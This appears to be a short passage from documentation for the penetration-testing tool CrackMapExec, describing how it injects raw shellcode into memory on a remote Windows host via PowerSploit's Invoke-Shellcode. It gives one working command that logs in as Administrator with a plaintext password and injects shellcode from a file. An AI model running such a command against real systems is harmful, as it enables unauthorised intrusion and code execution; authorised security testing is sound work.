#Shellcode Injection
CrackMapExec automates injecting shellcode in memory using PowerSploit's ```Invoke-Shellcode``` script, in the following example we're injecting raw shellcode located in the ```shellcode.bin``` file:

```
python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject shellcode --path ~/shellcode.bin
```